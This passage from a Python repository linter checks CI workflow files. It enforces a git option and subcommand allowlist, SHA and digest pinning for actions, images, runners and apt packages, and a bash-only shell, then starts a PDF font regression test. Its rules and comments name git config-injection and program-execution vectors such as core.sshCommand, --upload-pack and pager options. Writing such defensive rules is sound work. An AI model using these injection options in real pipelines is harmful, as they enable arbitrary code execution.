                    continue
                if tok in cargo_install_flag_only or (
                    re.fullmatch(r"-[A-Za-z]+", tok)
                    and all(f"-{ch}" in cargo_install_flag_only for ch in tok[1:])
                ):
                    ci += 1
                    continue
                errors.append(
                    f"{rel}: `cargo install` option `{tok}` is not in the pinned allowlist "
                    "(config/registry injection is forbidden, INV-08)"
                )
                ci += 1
        if re.search(r"--branch(?:=|\s)", text):
            errors.append(f"{rel}: unpinned `--branch` reference forbidden (use pinned 40-hex SHA)")
        # git commands are tokenized so global options (`--no-pager`, `-P`,
        # `--work-tree=...`, `-C`, ...) cannot hide the subcommand. Only an
        # allowlisted set of global options is accepted; any other option is
        # rejected. `-c` / `--config-env` are intentionally absent because they
        # inject arbitrary git config (core.fsmonitor, core.sshCommand, ...).
        # Clone/fetch/checkout/remote keep their pinned forms and other
        # ref-taking porcelain (reset/restore/merge/rebase/cherry-pick/worktree/
        # stash/clean/apply/branch/tag/pull/switch/submodule/config) is forbidden.
        git_flag_opts = {"--no-pager", "-P", "--paginate", "-p", "--no-replace-objects", "--literal-pathspecs", "--no-optional-locks"}
        allowed_git_c_targets = {"/tmp/guide-workspace", "${dest}"}
        for gm in re.finditer(r"(?<![A-Za-z0-9_@.-])(?:[A-Za-z0-9_.+-]+/)*git(?![A-Za-z0-9_@])", text):
            rest = text[gm.end():]
            seg = re.split(r"[\n;|&)]", rest, maxsplit=1)[0]
            toks = seg.split()
            idx = 0
            bad_opt = None
            while idx < len(toks):
                t = toks[idx]
                if not t.startswith("-"):
                    break
                if t == "-C":
                    val = toks[idx + 1] if idx + 1 < len(toks) else ""
                    if val not in allowed_git_c_targets:
                        errors.append(
                            f"{rel}: git -C target `{val}` is not allowed (only /tmp/guide-workspace "
                            "and ${dest}; INV-08)"
                        )
                    idx += 2
                    continue
                if any(t.startswith(o + "=") for o in ("-C",)):
                    bad_opt = t
                    break
                if t in git_flag_opts:
                    idx += 1
                    continue
                bad_opt = t
                break
            if bad_opt is not None:
                errors.append(
                    f"{rel}: git global option `{bad_opt}` is not allowed (unpinned code fetch, INV-08)"
                )
                continue
            if idx >= len(toks):
                continue
            sub = toks[idx]
            args = " ".join(toks[idx + 1:]).strip()
            if sub == "clone":
                if "--local" not in args or re.search(r"https?://|git@|\.git\b", args):
                    errors.append(f"{rel}: only `git clone --local` of this repo is allowed (got `git clone {args}`)")
                elif re.search(r"(?:^|\s)(?:-c\S*|--config(?:=|\s)|--upload-pack(?:=|\s)|--template(?:=|\s)|--separate-git-dir(?:=|\s))", args):
                    errors.append(f"{rel}: `git clone` config/helper options are forbidden (got `git clone {args}`)")
            elif sub == "fetch":
                if args != "origin ${rev}" and not re.fullmatch(r"--depth\s+1\s+origin\s+\$\{rev\}", args):
                    errors.append(
                        f"{rel}: fetch must target only the pinned sibling revision "
                        f'(`fetch --depth 1 origin "${{rev}}"`; got `git fetch {args}`)'
                    )
            elif sub == "checkout":
                toks2 = args.split()
                positional = [t for t in toks2 if not t.startswith("-")]
                pinned_target = len(positional) == 1 and (
                    positional[0] in ("FETCH_HEAD", "${GITHUB_SHA}", "$GITHUB_SHA", "${rev}", "$rev")
                    or FULL_SHA_RE.fullmatch(positional[0]) is not None
                )
                if "--detach" not in toks2 or not pinned_target:
                    errors.append(
                        f"{rel}: checkout must use --detach with a pinned SHA or pinned sibling "
                        f"revision (got `git checkout {args}`)"
                    )
            elif sub == "remote":
                if args != "add origin https://github.com/klaw-lean4/${repo}.git":
                    errors.append(f"{rel}: only the pinned sibling `remote add origin` form is allowed (got `git remote {args}`)")
            elif sub in ("grep", "log", "show", "diff", "blame") and any(
                t.startswith(("--open-files-in-pager", "-O"))
                or t in ("--ext-diff", "--textconv")
                for t in args.split()
            ):
                errors.append(
                    f"{rel}: `git {sub}` pager/external-diff options are forbidden "
                    "in workflows (arbitrary program execution, INV-08)"
                )
            elif sub in (
                # Read-only porcelain/plumbing used by the workflows. Every
                # other git subcommand fails closed: `difftool`/`mergetool`/
                # `bisect run` execute arbitrary programs, `fetch-pack` and
                # friends fetch unpinned objects, `config` injects config,
                # and ref-taking porcelain (pull/reset/merge/...) moves refs
                # to unpinned states (INV-08).
                "grep", "log", "show", "diff", "blame", "status", "rev-parse",
                "ls-files", "ls-tree", "cat-file", "describe", "shortlog",
                "name-rev", "merge-base", "diff-tree", "diff-index",
                "diff-files", "for-each-ref", "rev-list", "count-objects",
                "var", "check-ref-format", "hash-object",
            ):
                pass
            elif sub == "init":
                if re.search(r"(?:^|\s)(?:--template(?:=|\s)|-c\S*|--config(?:=|\s))", args):
                    errors.append(
                        f"{rel}: `git init` template/config options are forbidden "
                        f"(hook injection, INV-08); got `git init {args}`"
                    )
            else:
                errors.append(
                    f"{rel}: `git {sub}` is not in the pinned allowlist "
                    "(arbitrary program execution / unpinned fetch, INV-08)"
                )

    def _strip_quotes(v: str) -> str:
        v = v.strip()
        if len(v) >= 2 and v[0] == v[-1] and v[0] in "\"'":
            return v[1:-1]
        return v

    pinned_checkout_exprs = {
        "${GITHUB_SHA}",
        "$GITHUB_SHA",
        "${{github.sha}}",
        "${{github.event.pull_request.head.sha}}",
        "${{github.event.pull_request.base.sha}}",
    }

    def checkout_ref_is_pinned(value: str) -> bool:
        v = _strip_quotes(value)
        if FULL_SHA_RE.fullmatch(v):
            return True
        return re.sub(r"\s+", "", v) in pinned_checkout_exprs

    def parse_flow_mapping(body: str) -> dict[str, str]:
        inner = body.strip()
        if inner.startswith("{"):
            inner = inner[1:]
        if inner.endswith("}"):
            inner = inner[:-1]
        parts: list[str] = []
        cur = ""
        depth = 0
        quote = ""
        for ch in inner:
            if quote:
                cur += ch
                if ch == quote:
                    quote = ""
                continue
            if ch in "\"'":
                quote = ch
                cur += ch
            elif ch in "{[":
                depth += 1
                cur += ch
            elif ch in "}]":
                depth -= 1
                cur += ch
            elif ch == "," and depth == 0:
                parts.append(cur)
                cur = ""
            else:
                cur += ch
        if cur.strip():
            parts.append(cur)
        out: dict[str, str] = {}
        for part in parts:
            if ":" not in part:
                continue
            k, v = part.split(":", 1)
            out[_strip_quotes(k.strip())] = v.strip()
        return out

    def _parse_block_with(lines: list[str]) -> dict[str, str]:
        out: dict[str, str] = {}
        for line in lines:
            im = re.match(r"^\s*['\"]?([A-Za-z0-9_-]+)['\"]?\s*:\s*(.*)$", line)
            if im:
                out[im.group(1)] = im.group(2).strip()
        return out

    def _extract_step(uses_ref: str, item_lines: list[str]) -> tuple[str, dict[str, str]]:
        """Extract (uses_ref, with_inputs) from one step item, independent of key order or
        flow/block YAML style (INV-03/INV-08)."""
        if not item_lines:
            return uses_ref, {}
        first = item_lines[0]
        dash_col = len(first) - len(first.lstrip())
        dm = re.match(r"^(\s*)-(?:\s+(.*))?$", first)
        content = (dm.group(2) or "") if dm else first.strip()
        if content.lstrip().startswith("{"):
            # Flow mapping step: `- {uses: ..., with: {...}}`, possibly multi-line.
            joined = " ".join([content.strip()] + [l.strip() for l in item_lines[1:]])
            flow = parse_flow_mapping(joined)
            ref = _strip_quotes(flow.get("uses", uses_ref))
            with_raw = flow.get("with", "")
            inputs = parse_flow_mapping(with_raw) if with_raw.strip().startswith("{") else {}
            return ref, inputs
        # Block mapping step: content of `- ` on the first line, or a standalone
        # `-` line whose mapping begins on the next indented line (INV-03/INV-08).
        if content.strip():
            base = first.find(content, dash_col + 1)
            if base < 0:
                base = dash_col + 2
        else:
            base = next(
                (len(ln) - len(ln.lstrip()) for ln in item_lines[1:] if ln.strip()),
                dash_col + 2,
            )
        entries: list[tuple[int, str]] = [(base, content)]
        for ln in item_lines[1:]:
            if not ln.strip():
                continue
            entries.append((len(ln) - len(ln.lstrip()), ln.strip()))
        ref = uses_ref
        inputs: dict[str, str] = {}
        i = 0
        while i < len(entries):
            ind, text = entries[i]
            if ind != base:
                i += 1
                continue
            km = re.match(r"^['\"]?([A-Za-z0-9_-]+)['\"]?\s*:\s*(.*)$", text)
            if not km:
                i += 1
                continue
            key, rest = km.group(1), km.group(2).strip()
            block: list[str] = []
            j = i + 1
            while j < len(entries) and entries[j][0] > base:
                block.append(" " * entries[j][0] + entries[j][1])
                j += 1
            if key == "uses" and rest:
                ref = _strip_quotes(rest)
            elif key == "with":
                if rest.startswith("{"):
                    flow_text = rest
                    k = 0
                    while "}" not in flow_text and k < len(block):
                        flow_text += " " + block[k].strip()
                        k += 1
                    inputs = parse_flow_mapping(flow_text)
                else:
                    inputs = _parse_block_with(block)
            # `run:` blocks and other keys are skipped wholesale so a shell line
            # like `echo "uses: x"` cannot be mistaken for a step key.
            i = j
        return ref, inputs

    def workflow_step_inputs(raw_text: str) -> list[tuple[str, dict[str, str]]]:
        """Return (action_ref, with_inputs) for every step item that has `uses:`.

        Steps are parsed as list items: `with:` before or after `uses:` and flow
        mapping steps (`- {uses: ..., with: {...}}`) are all covered, including
        inside local composite action files.
        """
        lines = _strip_yaml_comments(raw_text).splitlines()
        steps: list[tuple[str, dict[str, str]]] = []
        n = len(lines)
        i = 0
        while i < n:
            line = lines[i]
            dm = re.match(r"^(\s*)-(?:\s+(.*))?$", line)
            if not dm:
                i += 1
                continue
            dash_indent = len(dm.group(1))
            item_lines = [line]
            j = i + 1
            while j < n:
                nxt = lines[j]
                if nxt.strip():
                    ni = len(nxt) - len(nxt.lstrip())
                    if ni <= dash_indent:
                        break
                item_lines.append(nxt)
                j += 1
            item_text = "\n".join(item_lines)
            if re.search(r"(?:^|[{\s,])['\"]?uses['\"]?\s*:", item_text):
                um = re.search(r"['\"]?uses['\"]?\s*:\s*['\"]?([^\s'\",}]+)", item_text)
                uses_ref = um.group(1) if um else ""
                steps.append(_extract_step(uses_ref, item_lines))
            i = j
        return steps

    def _check_version_file(value: str, rel: str, uses_ref: str, key: str) -> None:
        if value.startswith("/") or ".." in pathlib.PurePosixPath(value).parts:
            errors.append(
                f"{rel}: `uses: {uses_ref}` with.{key} `{value}` must be a repository-relative path"
            )
            return
        version_file = root / value
        if not version_file.is_file():
            errors.append(
                f"{rel}: `uses: {uses_ref}` with.{key} `{value}` does not exist"
            )
            return
        content = version_file.read_text(encoding="utf-8").strip()
        if not re.fullmatch(r"\d+\.\d+\.\d+", content):
            errors.append(
                f"{rel}: `uses: {uses_ref}` with.{key} `{value}` must contain an exact x.y.z version "
                f"(got `{content}`)"
            )

    def check_step_inputs(raw: str, rel: str) -> None:
        raw = _decode_yaml_escapes(raw)
        for uses_ref, inputs in workflow_step_inputs(raw):
            if "checkout" in uses_ref:
                allowed_checkout_inputs = {
                    "ref", "repository", "fetch-depth", "persist-credentials",
                }
                for key in sorted(inputs):
                    if key not in allowed_checkout_inputs:
                        errors.append(
                            f"{rel}: `uses: {uses_ref}` with.{key} is not allowed for checkout "
                            "(only ref/repository/fetch-depth/persist-credentials are reviewed; INV-08)"
                        )
                if "fetch-depth" in inputs and not re.fullmatch(
                    r"\d+", _strip_quotes(inputs["fetch-depth"])
                ):
                    errors.append(
                        f"{rel}: `uses: {uses_ref}` with.fetch-depth `{_strip_quotes(inputs['fetch-depth'])}` "
                        "must be a non-negative integer"
                    )
                if "persist-credentials" in inputs and _strip_quotes(
                    inputs["persist-credentials"]
                ) not in ("true", "false"):
                    errors.append(
                        f"{rel}: `uses: {uses_ref}` with.persist-credentials "
                        f"`{_strip_quotes(inputs['persist-credentials'])}` must be true or false"
                    )
            if "ref" in inputs and not checkout_ref_is_pinned(inputs["ref"]):
                errors.append(
                    f"{rel}: `uses: {uses_ref}` with.ref `{_strip_quotes(inputs['ref'])}` must pin "
                    "a 40-char commit SHA (or a fixed github.sha / GITHUB_SHA expression)"
                )
            if "repository" in inputs and "ref" not in inputs:
                errors.append(
                    f"{rel}: `uses: {uses_ref}` with.repository requires an explicitly pinned with.ref"
                )
            if "toolchain" in inputs and "toolchain" in uses_ref.lower():
                tv = _strip_quotes(inputs["toolchain"])
                if not re.fullmatch(r"\d+\.\d+\.\d+", tv):
                    errors.append(
                        f"{rel}: `uses: {uses_ref}` with.toolchain `{tv}` must pin an exact x.y.z "
                        "version (moving channel is forbidden)"
                    )
            if "node-version" in inputs and "setup-node" in uses_ref:
                nv = _strip_quotes(inputs["node-version"])
                if not re.fullmatch(r"\d+\.\d+\.\d+", nv):
                    errors.append(
                        f"{rel}: `uses: {uses_ref}` with.node-version `{nv}` must pin an exact "
                        "numeric x.y.z version (moving version is forbidden)"
                    )
            if "node-version-file" in inputs and "setup-node" in uses_ref:
                _check_version_file(
                    _strip_quotes(inputs["node-version-file"]), rel, uses_ref, "node-version-file"
                )
            if "python-version" in inputs and "setup-python" in uses_ref:
                pv = _strip_quotes(inputs["python-version"])
                if not re.fullmatch(r"\d+\.\d+\.\d+", pv):
                    errors.append(
                        f"{rel}: `uses: {uses_ref}` with.python-version `{pv}` must pin an exact "
                        "numeric x.y.z version (ranges/moving versions are forbidden)"
                    )
            if "python-version-file" in inputs and "setup-python" in uses_ref:
                _check_version_file(
                    _strip_quotes(inputs["python-version-file"]), rel, uses_ref, "python-version-file"
                )

    def fold_flow_lines(raw_text: str) -> list[str]:
        """Fold multi-line YAML flow `{...}` / `[...]` collections onto one logical line.

        Flow keys (`runs-on:`, `image:`) whose value starts on a continuation line
        otherwise escape line-oriented checks; block scalars (`run: |`, ...) are
        left untouched so shell braces/brackets cannot disturb flow tracking.
        """
        src_lines = _decode_yaml_escapes(_strip_yaml_comments(raw_text)).splitlines()
        out: list[str] = []
        buf = ""
        depth = 0
        block_indent: int | None = None
        for line in src_lines:
            stripped = line.strip()
            indent = len(line) - len(line.lstrip())
            if block_indent is not None:
                if not stripped or indent > block_indent:
                    if buf:
                        out.append(buf)
                        buf, depth = "", 0
                    out.append(line)
                    continue
                block_indent = None
            if depth == 0:
                if re.search(r":\s*[|>][+-]?\d*\s*$", line):
                    block_indent = indent
                    out.append(line)
                    continue
                if not stripped:
                    out.append(line)
                    continue
            delta = 0
            quote = ""
            for ch in line:
                if quote:
                    if ch == quote:
                        quote = ""
                    continue
                if ch in "\"'":
                    quote = ch
                elif ch in "{[":
                    delta += 1
                elif ch in "}]":
                    delta -= 1
            if depth > 0 or delta > 0:
                buf = f"{buf} {stripped}".strip() if buf else stripped
                depth += delta
                if depth <= 0:
                    out.append(buf)
                    buf, depth = "", 0
            else:
                out.append(line)
        if buf:
            out.append(buf)
        return out

    def check_container_refs(raw: str, rel: str) -> None:
        lines = fold_flow_lines(raw)
        images: list[str] = []

        def add_image(val: str) -> None:
            val = _strip_quotes(val.strip().rstrip(",}"))
            if val and val not in images:
                images.append(val)

        for idx, line in enumerate(lines):
            # Block-style `container:` / `image:` keys, including `container: {image: ...}`.
            m = re.match(r"""^\s*['"]?(container|image)['"]?\s*:\s*(.*?)\s*$""", line)
            if m:
                key, val = m.group(1), m.group(2)
                if val.startswith("{"):
                    if key == "image":
                        errors.append(
                            f"{rel}: `image:` must be a scalar container image pinned by "
                            "@sha256:<64-hex> digest (flow mapping is invalid; INV-08)"
                        )
                    else:
                        flow = parse_flow_mapping(val)
                        flow_img = _strip_quotes(flow.get("image", "").strip().rstrip(",}"))
                        if flow_img:
                            add_image(flow_img)
                        else:
                            errors.append(
                                f"{rel}: `container:` flow mapping must specify an `image:` "
                                "pinned by @sha256:<64-hex> digest (INV-08)"
                            )
                elif val:
                    add_image(val)
                else:
                    # Multi-line scalar (`image:\n  node:latest`, `container:\n  ubuntu`)
                    # or nested mapping (`container:\n  image: ...`): inspect the next content line.
                    key_indent = len(line) - len(line.lstrip())
                    nxt = next((ln for ln in lines[idx + 1:] if ln.strip()), None)
                    empty_err = (
                        f"{rel}: `{key}:` must specify a container image pinned by "
                        "@sha256:<64-hex> digest (INV-08)"
                    )
                    if nxt is None or len(nxt) - len(nxt.lstrip()) <= key_indent:
                        errors.append(empty_err)
                        continue
                    nxt_content = nxt.strip()
                    if re.match(
                        r"""^['"]?[A-Za-z0-9_-]+['"]?\s*:(?:\s|$)""", nxt_content
                    ):
                        if key == "image":
                            # `image:` expects a scalar; a nested mapping is not an image ref.
                            add_image(nxt_content)
                        else:
                            # `container:` nested mapping MUST contain an `image:` child key
                            # at that nested indent level; otherwise `container:\n  options: ...`
                            # without `image:` is invalid/unpinned.
                            child_indent = len(nxt) - len(nxt.lstrip())
                            has_child_image = False
                            for sub_ln in lines[idx + 1:]:
                                if not sub_ln.strip():
                                    continue
                                sub_ind = len(sub_ln) - len(sub_ln.lstrip())
                                if sub_ind <= key_indent:
                                    break
                                if sub_ind == child_indent and re.match(
                                    r"""^['"]?image['"]?\s*:""", sub_ln.strip()
                                ):
                                    has_child_image = True
                                    break
                            if not has_child_image:
                                errors.append(empty_err)
                    else:
                        add_image(nxt_content)
            # Inline `container:` / `image:` inside flow mappings, e.g. a docker action's
            # `runs: {using: docker, image: node:latest}`, a flow job `j: {container: {}}`,
            # or `j: {container: {options: --privileged}}`.
            if "{" in line:
                for cm in re.finditer(
                    r"""(?<![A-Za-z0-9_-])['"]?container['"]?\s*:\s*(\{[^}]*\}|[^\s,}]+)""",
                    line,
                ):
                    before = line[:cm.start()]
                    if before.count("{") > before.count("}"):
                        cval = cm.group(1).strip()
                        if cval.startswith("{"):
                            cflow = parse_flow_mapping(cval)
                            cimg = _strip_quotes(cflow.get("image", "").strip().rstrip(",}"))
                            if cimg:
                                add_image(cimg)
                            else:
                                errors.append(
                                    f"{rel}: `container:` flow mapping must specify an `image:` "
                                    "pinned by @sha256:<64-hex> digest (INV-08)"
                                )
                        elif cval:
                            add_image(cval)
                for fm in re.finditer(
                    r"""(?<![A-Za-z0-9_-])['"]?image['"]?\s*:\s*([^\s,}]+)""", line
                ):
                    before = line[:fm.start()]
                    if before.count("{") > before.count("}"):
                        fval = fm.group(1).strip()
                        if fval.startswith("{"):
                            errors.append(
                                f"{rel}: `image:` must be a scalar container image pinned by "
                                "@sha256:<64-hex> digest (INV-08)"
                            )
                        else:
                            add_image(fval)
                # Local docker action flow `runs: {using: docker}` missing `image:`.
                for dm in re.finditer(r"""(?<![A-Za-z0-9_-])['"]?runs['"]?\s*:\s*(\{[^}]*\})""", line):
                    rflow = parse_flow_mapping(dm.group(1))
                    if _strip_quotes(rflow.get("using", "")) == "docker":
                        rimg = _strip_quotes(rflow.get("image", "").strip().rstrip(",}"))
                        if not rimg:
                            errors.append(
                                f"{rel}: docker action `runs:` must specify an `image:` "
                                "pinned by @sha256:<64-hex> digest (INV-08)"
                            )
            mr = re.match(r"""^(\s*)['"]?runs['"]?\s*:\s*$""", line)
            if mr:
                r_indent = len(mr.group(1))
                nxt_r = next((ln for ln in lines[idx + 1:] if ln.strip()), None)
                if nxt_r is not None and (len(nxt_r) - len(nxt_r.lstrip())) > r_indent:
                    c_indent = len(nxt_r) - len(nxt_r.lstrip())
                    is_docker = False
                    has_r_image = False
                    for sub_ln in lines[idx + 1:]:
                        if not sub_ln.strip():
                            continue
                        sub_ind = len(sub_ln) - len(sub_ln.lstrip())
                        if sub_ind <= r_indent:
                            break
                        if sub_ind == c_indent:
                            sc = sub_ln.strip()
                            um = re.match(r"""^['"]?using['"]?\s*:\s*(.*?)\s*$""", sc)
                            if um and _strip_quotes(um.group(1)) == "docker":
                                is_docker = True
                            if re.match(r"""^['"]?image['"]?\s*:""", sc):
                                has_r_image = True
                    if is_docker and not has_r_image:
                        errors.append(
                            f"{rel}: docker action `runs:` must specify an `image:` "
                            "pinned by @sha256:<64-hex> digest (INV-08)"
                        )
        for image in images:
            if not re.fullmatch(r"[^\s@]+@sha256:[0-9a-f]{64}", image):
                errors.append(
                    f"{rel}: container image `{image}` must be pinned by @sha256:<64-hex> "
                    "digest (moving tag or local unpinned Dockerfile is forbidden; INV-08)"
                )

    def check_runner_and_apt(raw: str, rel: str) -> None:
        # Moving runner labels (ubuntu-latest) and unpinned apt packages are
        # moving references just like unpinned actions (INV-08): the runner
        # image and every apt package must be pinned to an exact version.
        text = _decode_yaml_escapes(_strip_yaml_comments(raw))
        lines = fold_flow_lines(raw)

        def parse_label_value(val: str) -> list[str]:
            val = val.strip()
            if val.startswith("["):
                inner = val[1:val.rfind("]")] if "]" in val else val[1:]
                return [_strip_quotes(p.strip()) for p in inner.split(",") if p.strip()]
            return [_strip_quotes(val)] if val else []

        def check_runs_on_labels(labels: list[str]) -> None:
            if not labels:
                errors.append(f"{rel}: `runs-on` must specify an exact runner image (INV-08)")
                return
            if "self-hosted" in labels:
                return
            for label in labels:
                if not re.fullmatch(r"(?:ubuntu-\d{2}\.\d{2}|windows-\d{4}|macos-\d+(?:\.\d+)?)", label):
                    errors.append(
                        f"{rel}: runs-on `{label}` must pin an exact runner image "
                        "(e.g. ubuntu-24.04; moving `-latest` labels are forbidden; INV-08)"
                    )

        for idx, line in enumerate(lines):
            # Block-style `runs-on:` key (quoted keys allowed), including block sequences
            # (`runs-on:\n  - ubuntu-latest` and the valid indentless `runs-on:\n- ubuntu-latest`).
            m = re.match(r"""^(\s*)['"]?runs-on['"]?\s*:\s*(.*?)\s*$""", line)
            if m:
                indent, val = len(m.group(1)), m.group(2)
                if val:
                    labels = parse_label_value(val)
                else:
                    labels = []
                    for nxt in lines[idx + 1:]:
                        item = re.match(r"^(\s*)-\s*(.*?)\s*$", nxt)
                        if not item or len(item.group(1)) < indent:
                            break
                        if item.group(2):
                            labels.append(_strip_quotes(item.group(2)))
                    if not labels:
                        nxt = next((ln for ln in lines[idx + 1:] if ln.strip()), None)
                        if nxt is not None:
                            nxt_indent = len(nxt) - len(nxt.lstrip())
                            nxt_content = nxt.strip()
                            if (
                                nxt_indent > indent
                                and not nxt_content.startswith("-")
                                and not re.match(
                                    r"""^['"]?[A-Za-z0-9_-]+['"]?\s*:(?:\s|$)""",
                                    nxt_content,
                                )
                            ):
                                labels = parse_label_value(nxt_content)
                check_runs_on_labels(labels)
                continue
            # Flow-mapping jobs (`evil-job: {runs-on: ubuntu-latest, ...}`) and other
            # inline forms not anchored at line start.
            if "{" in line:
                for fm in re.finditer(
                    r"""(?<![A-Za-z0-9_-])['"]?runs-on['"]?\s*:\s*(\[[^\]]*\]|[^\s,}]+)""", line
                ):
                    before = line[:fm.start()]
                    if before.count("{") > before.count("}"):
                        check_runs_on_labels(parse_label_value(fm.group(1)))
                for sm in re.finditer(
                    r"""(?<![A-Za-z0-9_-])['"]?shell['"]?\s*:\s*("[^"]*"|'[^']*'|[^,}\s]+)""",
                    line,
                ):
                    before = line[:sm.start()]
                    if before.count("{") > before.count("}"):
                        sval = _strip_quotes(sm.group(1).strip().rstrip(",}"))
                        if sval != "bash":
                            errors.append(
                                f"{rel}: `shell: {sval or '<empty>'}` is forbidden in workflows "
                                "(only `shell: bash` is allowed; inline interpreter execution / shell -c, INV-08)"
                            )
            ms = re.match(r"""^(\s*)(?:-\s+)?['"]?shell['"]?\s*:\s*(.*?)\s*$""", line)
            if ms and "{" not in line:
                s_indent, sval = len(ms.group(1)), _strip_quotes(ms.group(2))
                if not sval:
                    nxt_s = next((ln for ln in lines[idx + 1:] if ln.strip()), None)
                    if nxt_s is not None and (len(nxt_s) - len(nxt_s.lstrip())) > s_indent:
                        sval = _strip_quotes(nxt_s.strip())
                if sval != "bash":
                    errors.append(
                        f"{rel}: `shell: {sval or '<empty>'}` is forbidden in workflows "
                        "(only `shell: bash` is allowed; inline interpreter execution / shell -c, INV-08)"
                    )
        apt_text = normalize_cmd_text(raw, strip_names=True)
        for start, end in apt_install_arg_spans(apt_text):
            args = apt_text[start:end]
            pos = 0
            end_of_opts = False
            pkg_count = 0
            while True:
                tm = re.compile(r"\S+").search(args, pos)
                if not tm:
                    break
                token = tm.group(0)
                pos = tm.end()
                if not end_of_opts and token == "--":
                    # `--` ends option parsing only; following tokens are package names.
                    end_of_opts = True
                    continue
                if not end_of_opts and token.startswith("-"):
                    if apt_option_needs_arg(token):
                        nm = re.compile(r"\S+").search(args, pos)
                        pos = nm.end() if nm else len(args)
                    continue
                pkg_count += 1
                if not re.fullmatch(r"[a-z0-9][a-z0-9+.-]*=[^\s*]+", token):
                    errors.append(
                        f"{rel}: apt package `{token}` must pin an exact version "
                        "(`pkg=version`; unpinned apt install is forbidden; INV-08)"
                    )
            if pkg_count == 0:
                errors.append(
                    f"{rel}: apt install must specify at least one version-pinned `pkg=version` package (INV-08)"
                )

    def check_uses(text: str, rel: str, seen_local: frozenset[str]) -> None:
        for m in re.finditer(r"(?:^|[{,\s-])uses\s*:\s*(\S+)", text, flags=re.MULTILINE):
            ref = m.group(1).rstrip(",}]")
            if ref.startswith("./"):
                # Local composite action: allowed only inside .github/actions
                # and only when its own `uses:` are SHA-pinned recursively and
                # its `run:` steps obey the same command-level pinning gate.
                local_rel = ref[2:].rstrip("/")
                if not local_rel.startswith(".github/actions/") or ".." in local_rel.split("/"):
                    errors.append(f"{rel}: local action `{ref}` must live under .github/actions/")
                    continue
                if local_rel in seen_local:
                    errors.append(f"{rel}: local action `{ref}` recurses")
                    continue
                action_file = next(
                    (root / local_rel / name for name in ("action.yml", "action.yaml")
                     if (root / local_rel / name).is_file()),
                    None,
                )
                if action_file is None:
                    errors.append(f"{rel}: local action `{ref}` has no action.yml/action.yaml")
                    continue
                action_raw = action_file.read_text(encoding="utf-8")
                action_norm = normalize_cmd_text(action_raw)
                action_cmd_norm = normalize_cmd_text(action_raw, strip_names=True)
                action_rel = f"{local_rel}/{action_file.name}"
                check_uses(action_norm, action_rel, seen_local | {local_rel})
                check_step_inputs(action_raw, action_rel)
                check_container_refs(action_raw, action_rel)
                check_runner_and_apt(action_raw, action_rel)
                check_commands(action_cmd_norm, action_rel)
                continue
            if not re.fullmatch(r"[\w.-]+/[\w./-]+@[0-9a-f]{40}", ref):
                errors.append(f"{rel}: action `{ref}` must be pinned to a 40-char commit SHA")

    for path in wf_files:
        rel = f".github/workflows/{path.name}"
        raw = path.read_text(encoding="utf-8")
        text = normalize_cmd_text(raw)
        cmd_text = normalize_cmd_text(raw, strip_names=True)
        if "--skip-self-test" in text:
            errors.append(f"{rel}: CI must not pass --skip-self-test")
        if path.name != "guide-pdf.yml" and re.search(r"KLAW_(?:LEAN4|INGEST|PARSER|VERIFY)_REV", text):
            errors.append(f"{rel}: pinned KLAW_*_REV variables may only be defined/used in guide-pdf.yml")
        check_uses(text, rel, frozenset())
        check_step_inputs(raw, rel)
        check_container_refs(raw, rel)
        check_runner_and_apt(raw, rel)
        check_commands(cmd_text, rel)


def run_pdf_regression_tests(root: pathlib.Path) -> list[str]:
    errors: list[str] = []
    pandoc = shutil.which("pandoc")
    xelatex = shutil.which("xelatex")
    if not pandoc or not xelatex:
        return ["`--test-pdf` requires both `pandoc` and `xelatex` in PATH"]

    header_path = root / "docs" / "guide" / "tools" / "header.tex"
    lua_path = root / "docs" / "guide" / "tools" / "codeblock.lua"

    pre_macros = r"""\newcommand{\guidemain}{Noto Sans CJK KR}
\newcommand{\guidebold}{Noto Sans CJK KR Bold}
\newcommand{\guidemono}{DejaVu Sans Mono}
\newcommand{\guidehanmonofont}{Noto Sans Mono CJK KR}
\newcommand{\guidehanscale}{0.88}
\newcommand{\guidesym}{DejaVu Sans}
\newcommand{\guidechapprefix}{제}
\newcommand{\guidechapsuffix}{장}
\newcommand{\guidehyphenation}{\lefthyphenmin=62\relax\sloppy}
"""

    # Title exercises representative characters from SYM_SINGLE (§, ·) and every SYM_RANGES block
    # (α, —, •, …, ′, ₁, ℕ, ⊢, ⟦y⟧, ⤇) to prove title/body parity under \tracinglostchars=3.
    sample_md = (
        "# 제목 § · α — • … ′ ₁ ℕ ⊢ ► ⟦y⟧ ⤇ `ascii_code` 기호 {#chap-smoke}\n\n"
        "본문 기호: § · α — • … ′ ₁ ∀ ∃ ∧ ∨ ∈ ∉ ⊆ ⇒ ⟺ ∘ − ≤ ≥ ≠ ¬ ↔ ℕ ⟨2, 3⟩ ⟦R1⟧ ► ◄ ▼ △ ⤇.\n\n"
        "인라인 코드: `a  b` (연속 공백), `crates/klaw-tools/src/guide_build.rs:very-long-identifier\\with:separators`, "
        "`∘ − ≤ ℕ α₁ ⟦R1⟧ 한글`.\n\n"
        '```{.lean .numberLines startFrom="10" title="Sample.lean" #code-sample}\n'
        "theorem t : ∀ x ∈ S, x ≤ 10 ∧ x ≠ 0 ⇒ ℕ ⊢ ⟨x⟩ := by\n"
        "\tdecide -- 탭 정렬\t열 확인 (ｱ 반각 / 한글 2칸)\n"
        "```\n\n"
        "```text\n"
        "```\n"
    )
    # Minimal raw TeX probes for the standalone font-usage compile. A spy header
    # loaded after header.tex wraps the font family switches and logs the actual
    # \fontname\font for each macro/routing path (catches macro redefinitions
    # that leave the static parity set unchanged; INV-03/INV-10).
    font_probe_md = (
        "```{=latex}\n"
        "\\makeatletter\n"
        "\\def\\guide@spy@tag{gsym}\\setbox0=\\hbox{\\gsym{·}}\n"
        "\\def\\guide@spy@tag{gmsym}\\setbox0=\\hbox{\\gmsym{·}}\n"
        "\\def\\guide@spy@tag{gmhan}\\setbox0=\\hbox{\\gmhan{가}}\n"
        "\\def\\guide@spy@tag{interchar}\\setbox0=\\hbox{·}\n"
        "\\makeatother\n"
        "```\n"
    )
    font_spy_tex = r"""\makeatletter
\let\guide@orig@guidesymfont\guidesymfont
\let\guide@orig@guidesymmono\guidesymmono
\let\guide@orig@guidehanmono\guidehanmono
\def\guide@spy@tag{}
\def\guidesymfont{\guide@orig@guidesymfont\typeout{GUIDE-FONT-SPY:\guide@spy@tag=\fontname\font}}
\def\guidesymmono{\guide@orig@guidesymmono\typeout{GUIDE-FONT-SPY:\guide@spy@tag=\fontname\font}}
\def\guidehanmono{\guide@orig@guidehanmono\typeout{GUIDE-FONT-SPY:\guide@spy@tag=\fontname\font}}
\makeatother
"""

    with _SafeTemporaryDirectory() as td_str:
        td = pathlib.Path(td_str)
        pre_file = td / "pre.tex"
